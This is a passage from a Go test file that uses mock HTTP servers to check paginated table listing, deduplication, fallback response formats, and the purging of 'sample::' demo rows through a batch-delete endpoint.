	t.Cleanup(func() { listTablesPageSize = origPageSize })

	t.Run("single-page DataPager", func(t *testing.T) {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]interface{}{
				"success": true,
				"result": map[string]interface{}{
					"pageNum":  1,
					"pageSize": 20,
					"total":    1,
					"data": []map[string]interface{}{
						{"id": 9, "appId": 2, "name": "存量客户台账"},
					},
				},
			})
		}))
		t.Cleanup(srv.Close)

		api := NewClientAPI(client.NewClient(srv.URL, "apk-test"))
		tables, err := api.ListTables(2)
		if err != nil {
			t.Fatalf("ListTables failed: %v", err)
		}
		if len(tables) != 1 || tables[0].ID != 9 || tables[0].Name != "存量客户台账" {
			t.Fatalf("unexpected tables: %+v", tables)
		}
	})

	t.Run("multi-page DataPager with dedupe", func(t *testing.T) {
		listTablesPageSize = 2
		all := []TableInfo{
			{ID: 1, AppID: 2, Name: "t1"},
			{ID: 2, AppID: 2, Name: "t2"},
			{ID: 3, AppID: 2, Name: "t3"},
			{ID: 4, AppID: 2, Name: "t4"},
			{ID: 5, AppID: 2, Name: "t5"},
		}
		var pages []int
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			p := intFromQuery(r, "pageNum")
			ps := intFromQuery(r, "pageSize")
			pages = append(pages, p)
			start := (p - 1) * ps
			end := start + ps
			if end > len(all) {
				end = len(all)
			}
			slice := []TableInfo{}
			if start < len(all) {
				slice = append(slice, all[start:end]...)
				if p == 2 {
					// Duplicate ID 1 to verify deduplication preserves order.
					slice = append(slice, all[0])
				}
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]interface{}{
				"success": true,
				"result": map[string]interface{}{
					"pageNum":  p,
					"pageSize": ps,
					"total":    len(all),
					"data":     slice,
				},
			})
		}))
		t.Cleanup(srv.Close)

		api := NewClientAPI(client.NewClient(srv.URL, "apk-test"))
		tables, err := api.ListTables(2)
		if err != nil {
			t.Fatalf("ListTables failed: %v", err)
		}
		if len(pages) != 3 || pages[0] != 1 || pages[1] != 2 || pages[2] != 3 {
			t.Fatalf("expected pages [1 2 3], got %v", pages)
		}
		if len(tables) != 5 {
			t.Fatalf("expected 5 deduplicated tables, got %+v", tables)
		}
		for i, want := range all {
			if tables[i].ID != want.ID {
				t.Fatalf("index %d: got id %d, want %d", i, tables[i].ID, want.ID)
			}
		}
	})

	t.Run("DataPager total=0 stops on partial page", func(t *testing.T) {
		listTablesPageSize = 2
		pageData := map[int][]TableInfo{
			1: {{ID: 1, AppID: 2, Name: "t1"}, {ID: 2, AppID: 2, Name: "t2"}},
			2: {{ID: 3, AppID: 2, Name: "t3"}, {ID: 4, AppID: 2, Name: "t4"}},
			3: {{ID: 5, AppID: 2, Name: "t5"}},
		}
		var pages []int
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			p := intFromQuery(r, "pageNum")
			pages = append(pages, p)
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]interface{}{
				"success": true,
				"result": map[string]interface{}{
					"pageNum":  p,
					"pageSize": 2,
					"total":    0,
					"data":     pageData[p],
				},
			})
		}))
		t.Cleanup(srv.Close)

		api := NewClientAPI(client.NewClient(srv.URL, "apk-test"))
		tables, err := api.ListTables(2)
		if err != nil {
			t.Fatalf("ListTables failed: %v", err)
		}
		if len(pages) != 3 {
			t.Fatalf("expected 3 pages, got %v", pages)
		}
		if len(tables) != 5 {
			t.Fatalf("expected 5 tables, got %+v", tables)
		}
	})

	t.Run("list and records keys fallback", func(t *testing.T) {
		for _, key := range []string{"list", "records"} {
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				_ = json.NewEncoder(w).Encode(map[string]interface{}{
					"success": true,
					"result": map[string]interface{}{
						"total": 1,
						key:     []map[string]interface{}{{"id": 7, "appId": 2, "name": "k-" + key}},
					},
				})
			}))
			api := NewClientAPI(client.NewClient(srv.URL, "apk-test"))
			tables, err := api.ListTables(2)
			srv.Close()
			if err != nil || len(tables) != 1 || tables[0].ID != 7 {
				t.Fatalf("key=%s: err=%v tables=%+v", key, err, tables)
			}
		}
	})

	t.Run("legacy bare array fallback", func(t *testing.T) {
		calls := 0
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			calls++
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]interface{}{
				"success": true,
				"result":  []map[string]interface{}{{"id": 11, "appId": 2, "name": "legacy"}},
			})
		}))
		t.Cleanup(srv.Close)

		api := NewClientAPI(client.NewClient(srv.URL, "apk-test"))
		tables, err := api.ListTables(2)
		if err != nil {
			t.Fatalf("ListTables failed: %v", err)
		}
		if calls != 1 || len(tables) != 1 || tables[0].ID != 11 {
			t.Fatalf("calls=%d tables=%+v", calls, tables)
		}
	})
}

func TestPurgeDemo_PaginationWhenTotalZero(t *testing.T) {
	origPageSize := demoQueryPageSize
	demoQueryPageSize = 2
	t.Cleanup(func() { demoQueryPageSize = origPageSize })

	allRows := []RecordRow{
		{ID: 101, Data: map[string]interface{}{"1": "sample::a"}},
		{ID: 102, Data: map[string]interface{}{"1": "real::a"}},
		{ID: 103, Data: map[string]interface{}{"1": "sample::b"}},
		{ID: 104, Data: map[string]interface{}{"1": "real::b"}},
		{ID: 105, Data: map[string]interface{}{"1": "sample::c"}},
	}
	var queriedPages []int
	var deletedIDs []int64

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Path string                 `json:"path"`
			Body map[string]interface{} `json:"body"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		switch req.Path {
		case "/basicdata/record/listNew":
			p := int(req.Body["pageNum"].(float64))
			ps := int(req.Body["pageSize"].(float64))
			queriedPages = append(queriedPages, p)
			start := (p - 1) * ps
			end := start + ps
			if end > len(allRows) {
				end = len(allRows)
			}
			slice := []RecordRow{}
			if start < len(allRows) {
				slice = allRows[start:end]
			}
			// Simulate backend returning total=0 even when data is non-empty.
			_ = json.NewEncoder(w).Encode(map[string]interface{}{
				"success": true,
				"result":  map[string]interface{}{"pageNum": p, "pageSize": ps, "total": 0, "data": slice},
			})
		case "/basicdata/record/batchDelete":
			for _, rawID := range req.Body["ids"].([]interface{}) {
				deletedIDs = append(deletedIDs, int64(rawID.(float64)))
			}
			_ = json.NewEncoder(w).Encode(map[string]interface{}{"success": true, "result": true})
		default:
			http.Error(w, "unexpected path: "+req.Path, http.StatusNotFound)
		}
	}))
	t.Cleanup(srv.Close)

	stateFile := filepath.Join(t.TempDir(), "state.json")
	st := &InstallationState{
		Schema: "lingtong-installation-state/1",
		Status: "INSTALLED",
		Resources: StateResources{
			Tables: map[string]TableState{
				"items": {
					BasicDataID:    9,
					SchemaID:       8,
					PrimaryKey:     "pk",
					KeyToID:        map[string]string{"pk": "1"},
					DemoRowsSeeded: 3,
				},
			},
		},
	}
	if err := SaveStateAtomic(stateFile, st); err != nil {
		t.Fatal(err)
	}

	api := NewClientAPI(client.NewClient(srv.URL, "apk-test"))
	res, err := PurgeDemo(api, stateFile, "sample::")
	if err != nil {
		t.Fatalf("PurgeDemo failed: %v", err)
	}
	if len(queriedPages) != 3 || queriedPages[0] != 1 || queriedPages[1] != 2 || queriedPages[2] != 3 {
		t.Fatalf("expected pages [1 2 3], got %v", queriedPages)
	}
	if res.DeletedDemoRows != 3 {
		t.Fatalf("expected 3 deleted demo rows, got %d", res.DeletedDemoRows)
	}
	if len(deletedIDs) != 3 || deletedIDs[0] != 101 || deletedIDs[1] != 103 || deletedIDs[2] != 105 {
		t.Fatalf("expected deleted IDs [101 103 105], got %v", deletedIDs)
	}
}
